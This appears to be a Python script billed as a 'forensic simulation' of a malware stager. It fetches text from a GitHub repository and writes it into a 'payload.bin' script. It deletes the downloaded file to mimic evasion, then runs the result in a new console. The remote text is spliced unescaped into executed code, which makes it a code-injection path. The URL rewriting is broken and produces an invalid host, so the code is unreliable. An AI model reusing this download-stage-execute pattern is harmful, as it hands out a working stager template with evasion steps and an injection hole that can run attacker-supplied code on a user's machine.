import os
import sys
import subprocess
import requests

# The specific URL requested
GITHUB_BLOB_URL = "https://github.com/victor-langley/script/blob/main/downloader.txt"

# Convert the web page URL to the raw text URL automatically
TARGET_URL = GITHUB_BLOB_URL.replace("github.com", "://githubusercontent.com").replace("/blob/", "/")

DOWNLOADED_TEXT = "downloader_receipt.txt"
FINAL_PAYLOAD = "payload.bin"

def download_text_payload(url, output_path):
    print(f"[+] Connecting directly to target: {GITHUB_BLOB_URL}")
    print(f"[+] Fetching underlying data stream via: {url}")
    try:
        response = requests.get(url, timeout=10)
        response.raise_for_status()
        
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(response.text)
        print(f"[+] Download complete. Saved raw data to: {output_path}")
        return True
    except Exception as e:
        print(f"[-] Connection failed: {e}")
        return False

def convert_and_execute(source_path, dest_path):
    print(f"[+] Modifying file structure: Compiling {source_path} into binary formatting standard ({dest_path})")
    try:
        # Read what was pulled down from GitHub
        with open(source_path, "r", encoding="utf-8") as f:
            retrieved_content = f.read().strip()
            
        print(f"[+] Read content from GitHub: '{retrieved_content}'")
        
        # Build a safe executable python sequence inside the .bin extension container
        # Real binary formats (.exe/.bin) require compiling, but for simulation, 
        # saving standard commands into the file allows Python to execute it cleanly.
        with open(dest_path, "w", encoding="utf-8") as f:
            f.write(f'print("\\n[!] ALERT: Simulated payload active!")\n')
            f.write(f'print("Contents extracted from remote repository: {retrieved_content}")\n')
            f.write(f'input("\\nPress Enter to close payload process...")\n')
            
        # Clean up intermediate receipt file to mimic common evasion tactics
        if os.path.exists(source_path):
            os.remove(source_path)
            
        print(f"[+] Executing newly generated target file: {dest_path}")
        
        # Launch the generated .bin file in a separate standalone process window
        subprocess.Popen([sys.executable, dest_path], creationflags=subprocess.CREATE_NEW_CONSOLE)
        print("[+] Execution thread successfully initialized.")
    except Exception as e:
        print(f"[-] Failed to execute payload: {e}")

if __name__ == "__main__":
    print("=== Forensic Simulation: Stager & Extension Conversion ===")
    if download_text_payload(TARGET_URL, DOWNLOADED_TEXT):
        convert_and_execute(DOWNLOADED_TEXT, FINAL_PAYLOAD)
